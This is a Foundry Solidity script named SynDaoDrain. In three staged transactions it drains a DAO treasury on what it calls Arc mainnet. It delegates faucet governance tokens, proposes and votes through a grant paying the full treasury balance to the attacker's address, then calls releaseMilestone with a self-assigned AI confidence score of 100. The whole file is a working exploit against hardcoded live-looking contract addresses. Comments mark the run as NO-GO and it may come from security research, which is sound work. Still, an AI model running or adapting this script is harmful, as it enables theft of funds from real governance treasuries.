// SPDX-License-Identifier: MIT
pragma solidity 0.8.30;

import "forge-std/Script.sol";
import {console2} from "forge-std/console2.sol";

interface IERC20Votes {
    function balanceOf(address) external view returns (uint256);
    function getVotes(address) external view returns (uint256);
    function getPastVotes(address, uint256) external view returns (uint256);
    function delegate(address delegatee) external;
}
interface IGovernor {
    function proposalCount() external view returns (uint256);
    function executionDelay() external view returns (uint256);
    function propose(
        string calldata title,
        string calldata description,
        string calldata category,
        uint256 votingDuration,
        uint256 treasuryImpactValue,
        address executionTarget,
        string calldata deliverableURI
    ) external returns (uint256);
    function castVote(uint256 proposalId, uint8 support) external returns (uint256);
    function state(uint256 proposalId) external view returns (uint8);
    function getProposalExecutionData(uint256 proposalId) external view returns (
        address executionTarget,
        uint256 treasuryImpactValue,
        bytes32 deliverableHash,
        string memory deliverableURI,
        uint8 proposalState
    );
}
interface ITreasury {
    function usdcToken() external view returns (address);
    function usdcBalance() external view returns (uint256);
    function humanReviewThreshold() external view returns (uint256);
    function minConfidenceScore() external view returns (uint8);
    function paused() external view returns (bool);
    function releaseMilestone(
        uint256 proposalId,
        uint256 milestoneId,
        bytes32 documentHash,
        bytes32 invoiceHash,
        address recipient,
        uint256 amount,
        uint8 aiConfidenceScore
    ) external;
}

/// @notice EX-295 Syn DAO permissionless governance + Treasury release drain (Arc mainnet chain 5042).
/// @dev NO-GO: gross 0.33 USDC << $5 threshold; requires 120s vote + 172,800s executionDelay.
///      Stages are separate because proposal snapshotBlock = block.number - 1 and execution has a 2-day delay.
///      Stage 1: delegate sARC (requires 10 sARC from the public faucet first; faucet is off-chain HTTP).
///      Stage 2: propose grant paying attacker + castVote(1). Must run >=1 block after stage 1.
///      Stage 3: after 120s voting + 172800s executionDelay, releaseMilestone to attacker.
///      Reads PRIVATE_KEY / RPC_URL from env only. Dry-run is default in submit.sh.
contract SynDaoDrain is Script {
    address constant TOKEN = 0x8f4b429794ABa4607d177b100Cc5e481D22d0ad4;
    address constant GOVERNOR = 0x4f76Fc6a76b16F58826739aC8EeCf7067FDE0025;
    address constant TREASURY = 0x8205e9782Fe54fD2aaD895b436B695db169F3d7B;
    address constant USDC = 0x3600000000000000000000000000000000000000;

    function _preflight(address attacker) internal view returns (ITreasury treasury, IGovernor governor) {
        require(block.chainid == 5042, "WRONG CHAIN: expected Arc mainnet 5042");
        require(TOKEN.code.length > 0 && GOVERNOR.code.length > 0 && TREASURY.code.length > 0, "missing code");
        treasury = ITreasury(TREASURY);
        governor = IGovernor(GOVERNOR);
        require(!treasury.paused(), "Treasury paused");
        require(treasury.usdcToken() == USDC, "unexpected usdcToken");
        require(treasury.humanReviewThreshold() == 50_000_000, "unexpected humanReviewThreshold");
        require(treasury.minConfidenceScore() == 80, "unexpected minConfidenceScore");
        require(governor.executionDelay() == 2 days, "unexpected executionDelay");
        console2.log("chain_id:", block.chainid);
        console2.log("sender:", attacker);
        console2.log("proposalCount:", governor.proposalCount());
        console2.log("treasury_usdcBalance:", treasury.usdcBalance());
    }

    function runStage1(address attacker) internal {
        _preflight(attacker);
        require(IERC20Votes(TOKEN).balanceOf(attacker) >= 10 ether, "need >=10 sARC (claim public faucet first)");
        console2.log("sARC_balance:", IERC20Votes(TOKEN).balanceOf(attacker));
        console2.log("votes_before:", IERC20Votes(TOKEN).getVotes(attacker));
        vm.startBroadcast(vm.envUint("PRIVATE_KEY"));
        IERC20Votes(TOKEN).delegate(attacker);
        vm.stopBroadcast();
        console2.log("stage1 done; wait >=1 block before stage 2");
    }

    function runStage2(address attacker) internal {
        (ITreasury treasury, IGovernor governor) = _preflight(attacker);
        require(IERC20Votes(TOKEN).balanceOf(attacker) >= 10 ether, "need >=10 sARC");
        require(IERC20Votes(TOKEN).getPastVotes(attacker, block.number - 1) >= 10 ether, "no snapshot votes yet; wait 1 block after stage1");
        uint256 bal = treasury.usdcBalance();
        require(bal > 0, "treasury usdcBalance is zero");
        require(bal <= treasury.humanReviewThreshold(), "balance above permissionless release threshold; need supermajority");
        string memory uri = vm.envOr("DELIVERABLE_URI", string("https://example.org/syn-dao-proof"));
        uint256 duration = vm.envOr("VOTING_DURATION", uint256(120));
        string memory title = vm.envOr("PROPOSAL_TITLE", string("community grant"));
        string memory desc = vm.envOr("PROPOSAL_DESC", string("permissionless release proof"));
        string memory cat = vm.envOr("PROPOSAL_CATEGORY", string("grant"));
        uint256 beforeCount = governor.proposalCount();
        console2.log("proposing amount:", bal);
        console2.log("voting_duration_seconds:", duration);
        vm.startBroadcast(vm.envUint("PRIVATE_KEY"));
        uint256 id = governor.propose(title, desc, cat, duration, bal, attacker, uri);
        uint256 weight = governor.castVote(id, 1);
        vm.stopBroadcast();
        require(id == beforeCount + 1, "unexpected proposal id");
        console2.log("proposal_id:", id);
        console2.log("vote_weight:", weight);
        console2.log("stage2 done; wait votingDuration + 172800s executionDelay before stage 3");
    }

    function runStage3(address attacker) internal {
        (ITreasury treasury, IGovernor governor) = _preflight(attacker);
        uint256 id = vm.envUint("PROPOSAL_ID");
        (address target, uint256 amount, bytes32 dHash, string memory uri, uint8 pState) =
            governor.getProposalExecutionData(id);
        require(target == attacker, "proposal executionTarget != sender");
        require(amount > 0 && amount <= treasury.humanReviewThreshold(), "proposal amount invalid/above threshold");
        require(amount == treasury.usdcBalance(), "live usdcBalance changed since proposal");
        require(pState == 4, "proposal not Succeeded (need voting ended + 2d delay)");
        require(dHash == keccak256(bytes(uri)), "deliverable hash mismatch");
        require(dHash != bytes32(0), "empty deliverable hash");
        require(treasury.usdcBalance() >= amount, "insufficient usdcBalance");
        bytes32 invoiceHash = keccak256(abi.encodePacked("ex295-invoice-", id));
        console2.log("proposal_id:", id);
        console2.log("amount_micro_usdc:", amount);
        console2.log("deliverable_uri:", uri);
        vm.startBroadcast(vm.envUint("PRIVATE_KEY"));
        treasury.releaseMilestone(id, 0, dHash, invoiceHash, attacker, amount, 100);
        vm.stopBroadcast();
        console2.log("treasury_usdcBalance_after:", treasury.usdcBalance());
    }

    function run() external {
        uint256 stage = vm.envUint("STAGE");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        if (stage == 1) runStage1(attacker);
        else if (stage == 2) runStage2(attacker);
        else if (stage == 3) runStage3(attacker);
        else revert("STAGE must be 1, 2, or 3");
    }
}
